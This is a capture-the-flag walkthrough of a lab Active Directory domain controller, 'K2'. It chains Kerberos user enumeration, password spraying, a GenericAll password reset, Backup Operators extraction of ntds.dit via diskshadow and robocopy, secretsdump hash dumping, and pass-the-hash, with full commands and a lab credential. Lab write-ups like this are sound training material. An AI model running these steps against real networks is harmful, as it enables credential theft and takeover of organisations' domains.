# K2 - Walkthrough

A domain controller box (`k2.thm`) taken from an unauthenticated nmap scan all the way to Administrator. The path used leftover credentials from the connected web app box - K2 Base Camp, a custom Active Directory group misconfiguration, and a Backup Operators privilege abuse to pull the NTDS database. No CVEs or exploits, just enumeration, password logic, and ACL abuse.

---

## Reconnaissance

A full TCP nmap scan against the target returned a classic domain controller fingerprint. Kerberos (88), LDAP and Global Catalog (389/636/3268/3269), kpasswd (464), and ADWS (9389) were all present alongside SMB, RPC, WinRM, and RDP.

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```

The service version scan confirmed the box was a Windows Server 2019 domain controller for `k2.thm` (NetBIOS `K2`, hostname `K2Server.k2.thm`), with SMB signing enabled and required. That ruled out any SMB relay attack against the DC itself. Clock skew was close to zero, so Kerberos ticket timing was not going to be a problem later.

With the domain and hostname confirmed, local name resolution was set up before anything else:

```bash
echo "<DC-IP> k2.thm K2Server.k2.thm K2SERVER" | sudo tee -a /etc/hosts
```

---

## Enumeration

Unauthenticated enumeration started broad and narrowed quickly. SMB accepted a null session at the connection level, but LSA and SAMR lookups (`--rid-brute`, `--users`) were denied. The null session could connect but could not enumerate. RPC null sessions, anonymous LDAP binds past the RootDSE, and a DNS zone transfer attempt were all closed off in the same way.

```bash
nxc smb k2.thm -u '' -p ''
nxc smb k2.thm -u '' -p '' --rid-brute
rpcclient -U '' -N k2.thm
ldapsearch -x -H ldap://k2.thm -b "DC=k2,DC=thm"
dig axfr k2.thm @<DC-IP>
```

The approach that actually worked was Kerberos pre-authentication enumeration. It needs no credential and cannot trigger a lockout, since it only reads KDC error codes rather than submitting real logon attempts. This room continued from an earlier one, which had left behind two full names (James Bold, Rose Bud) and a set of credentials from that earlier machine. Instead of guessing at `sAMAccountName` formats, those names were expanded into common AD naming conventions and fed to Kerbrute:

```bash
kerbrute userenum -d k2.thm --dc <DC-IP> users.txt
```

This confirmed the domain's naming convention was first initial plus last name, and surfaced three real accounts:

```
j.bold@k2.thm
r.bud@k2.thm
administrator@k2.thm
```

That was the missing piece. The leftover passwords had been failing against `james` and `rose` simply because those were not the real account names.

---

## Credential Validation and Reuse

With the correct usernames in hand, the carried over passwords were retested. `r.bud` authenticated right away:

```bash
nxc smb k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8'
```

`j.bold`'s carried over password failed, which made sense once it turned out to belong to a different room entirely. `root` never matched anything, which fit with it being a local Linux account from the earlier box rather than a domain account.

A WinRM check against `r.bud` returned `Pwn3d!`, confirming she was a member of **Remote Management Users** and could get an interactive shell:

```bash
nxc winrm k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8'
```

---

## Domain Enumeration with Credentialed Access

Once authenticated as `r.bud`, a full SMB enumeration pass was run for shares, the user list, and the password policy:

```bash
nxc smb k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8' --shares
nxc smb k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8' --users
nxc smb k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8' --pass-pol
```

Shares were all default (`ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`). The user enumeration surfaced a fourth account not seen before, `j.smith`, alongside `Administrator`, `Guest`, and `krbtgt`. The password policy returned the single most important fact of the whole engagement:

```
Account Lockout Threshold: None
```

With no lockout configured, every credential guess or brute force attempt against this domain was effectively free for the rest of the engagement.

Kerberoasting and AS-REP roasting were both tried against the domain using the `r.bud` credential, on the chance a service account or a pre-auth disabled account would hand over an easy hash to crack:

```bash
nxc ldap k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8' --asreproast asrep.txt
nxc ldap k2.thm -u 'r.bud' -p 'vRMkaVgdfxhW!8' --kerberoasting kerb.txt
```

Both came back empty. No accounts had pre-auth disabled, and nothing in the domain carried an SPN. That ruled out the Kerberos based credential attacks entirely and confirmed the real path up would run through password logic and ACL abuse instead.

---

## Initial Foothold

With `r.bud` confirmed for WinRM, a shell was opened directly:

```bash
evil-winrm -i <DC-IP> -u r.bud -p 'vRMkaVgdfxhW!8'
```

Her `Documents` folder held two files that turned out to be the key to the rest of the box: `notes.txt` and `note_to_james.txt`. Together they described a password policy dispute. James's old password, `rockyou`, had been rejected by policy for being letters only, and his remote access was pulled for it. He fixed the password by keeping the base word and adding characters to satisfy the new rules: minimum length 6 to 12, at least one special character, and at least one number from 0 to 999.

Running `whoami /groups` and `whoami /priv` on `r.bud` also showed membership in a non-default domain group, **IT Staff 2**, plus an enabled `SeMachineAccountPrivilege`. Neither led anywhere directly for her, but it was the first sign that this domain's privilege structure was built around custom groups rather than default AD roles.

---

## Mapping the Domain with BloodHound

To find the real path from `r.bud` to Administrator, a full collection was run against the domain using her credentials:

```bash
bloodhound-python -u r.bud -p 'vRMkaVgdfxhW!8' -d k2.thm -ns <DC-IP> -c all --zip
```

The resulting graph (BloodHound Legacy, neo4j backed) showed that `r.bud` and `IT Staff 2` held no useful outbound control over anything. The real route ran through a different account. Three ACE relationships chained together into a full path to Domain Admin.

`j.bold` is a member of a custom group, **IT Staff 1**. IT Staff 1 holds `GenericAll` over the user object `j.smith`, which is full control of that account. `j.smith` is a member of the built in **Backup Operators** group, which grants `SeBackupPrivilege` and `SeRestorePrivilege`, the ability to read any file on the system regardless of its ACL, including the AD database itself.

That meant the whole chain came down to one missing piece: recovering `j.bold`'s real password.

---

## Password Reconstruction

The notes had already described how the password was built: base word `rockyou`, plus a special character and a number from 0 to 999, added to satisfy the policy. The first attempts assumed the added characters were appended to the end of the base word, generated with hashcat mask mode and sprayed with no fear of lockout:

```bash
hashcat -a 3 --stdout 'rockyou?s?d' > james.txt
hashcat -a 3 --stdout 'rockyou?d?s' >> james.txt
```

That came back empty, as did a wider sweep covering 1, 2, and 3 digit numbers appended in both orders, around 72,600 candidates, tested against the live KDC with Kerbrute:

```bash
kerbrute bruteuser -d k2.thm --dc <DC-IP> james2.txt j.bold
```

The miss pointed at a wrong assumption about placement, not content. Expanding the candidate set to cover the special character and number placed in front of the base word, and split across both ends, found it almost right away:

```bash
hashcat -a 3 --stdout '?s?drockyou' > james4.txt
hashcat -a 3 --stdout '?d?srockyou' >> james4.txt
hashcat -a 3 --stdout '?srockyou?d' >> james4.txt
hashcat -a 3 --stdout '?drockyou?s' >> james4.txt
kerbrute bruteuser -d k2.thm --dc <DC-IP> james4.txt j.bold
```

```
[+] VALID LOGIN: j.bold@k2.thm:[REDACTED]
```

As expected from the notes ("I have removed your Remote Access"), `j.bold` was not a member of Remote Management Users. This credential was useful only for authenticated network operations, not for an interactive shell.

---

## Privilege Escalation via ACL Abuse (GenericAll)

Using `j.bold`'s recovered credential, `j.smith`'s password was reset directly over RPC, using the `GenericAll` right that `IT Staff 1` (and therefore `j.bold`, as a member) held over her account:

```bash
rpcclient -U 'k2.thm\j.bold%[REDACTED]' <DC-IP>
# at the rpcclient prompt:
setuserinfo2 j.smith 23 '[REDACTED]'
```

`j.smith` was confirmed as a member of Remote Management Users, so the reset credential opened a direct shell:

```bash
evil-winrm -i <DC-IP> -u j.smith -p '[REDACTED]'
```

The user flag was recovered from this session.

---

## Privilege Escalation via Backup Operators (NTDS Extraction)

`whoami /priv` on `j.smith` confirmed `SeBackupPrivilege` and `SeRestorePrivilege`, both enabled. This was the payoff of her Backup Operators membership. The plan was to snapshot the C: volume with a Volume Shadow Copy, which bypasses the file lock on the live AD database, pull `ntds.dit` and the `SYSTEM` registry hive out of the snapshot, and crack them offline.

A `diskshadow` script was built to create and expose the shadow copy:

```powershell
$lines = @("set metadata C:\temp\meta.cab","set context persistent nowriters","add volume c: alias cdrive","create","expose %cdrive% w:")
Set-Content -Path C:\temp\dsscript.txt -Value $lines -Encoding ascii
```

```
diskshadow /s C:\temp\dsscript.txt
```

The shadow copy was exposed as `W:\`. A standard `Copy-Item` against the files inside it failed with `UnauthorizedAccessException`. PowerShell's native copy command does not use backup semantics even when the privilege is held. Switching to `robocopy`'s backup mode flag fixed it, since that flag explicitly opens files using the backup API that `SeBackupPrivilege` authorizes:

```
robocopy W:\Windows\NTDS C:\temp ntds.dit /B
robocopy W:\Windows\System32\config C:\temp SYSTEM /B
```

Both files copied successfully and were pulled off the box using evil-winrm's built in file transfer:

```
cd C:\temp
download ntds.dit
download SYSTEM
```

---

## Domain Compromise

With both files on the attacking host, Impacket's `secretsdump` was run in local mode to decrypt the AD database offline:

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

This dumped the NTLM hash for every account in the domain, including Administrator's:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
```

That hash satisfied the Administrator NTLM hash objective directly, and it was immediately usable for a pass the hash login since NTLM authentication accepts the hash as is, no cracking required:

```bash
nxc winrm k2.thm -u Administrator -H [REDACTED]
evil-winrm -i <DC-IP> -u Administrator -H [REDACTED]
```

From the resulting Administrator shell, the root flag was recovered from the Administrator desktop, completing the box.

---

## Summary

| Objective | Result |
|---|---|
| Usernames found (alphabetical, excluding Administrator) | `Guest, j.bold, j.smith, krbtgt, r.bud` |
| User flag | Recovered from `j.smith`'s session (value redacted) |
| Root flag | Recovered from the Administrator session via pass the hash (value redacted) |
| Administrator NTLM hash | Recovered via NTDS dump (value redacted) |

The full chain, start to finish:

1. Unauthenticated recon fingerprinted the box as a DC. Kerberos user enumeration resolved the domain's naming convention.
2. A leftover password from a prior room gave an initial foothold (`r.bud`) once paired with the correct username.
3. A no lockout password policy made aggressive offline guessing safe. Notes left in `r.bud`'s profile described exactly how a second user's (`j.bold`) password had been built.
4. BloodHound mapped a three hop ACL chain. `j.bold` belongs to `IT Staff 1`, which holds `GenericAll` over `j.smith`, who belongs to Backup Operators. That chain led straight to domain compromise.
5. Cracking `j.bold`'s password unlocked a `GenericAll` reset of `j.smith`, whose Backup Operators rights were then used to extract and dump the entire NTDS database. That yielded Administrator's hash and, through pass the hash, full control of the domain controller.
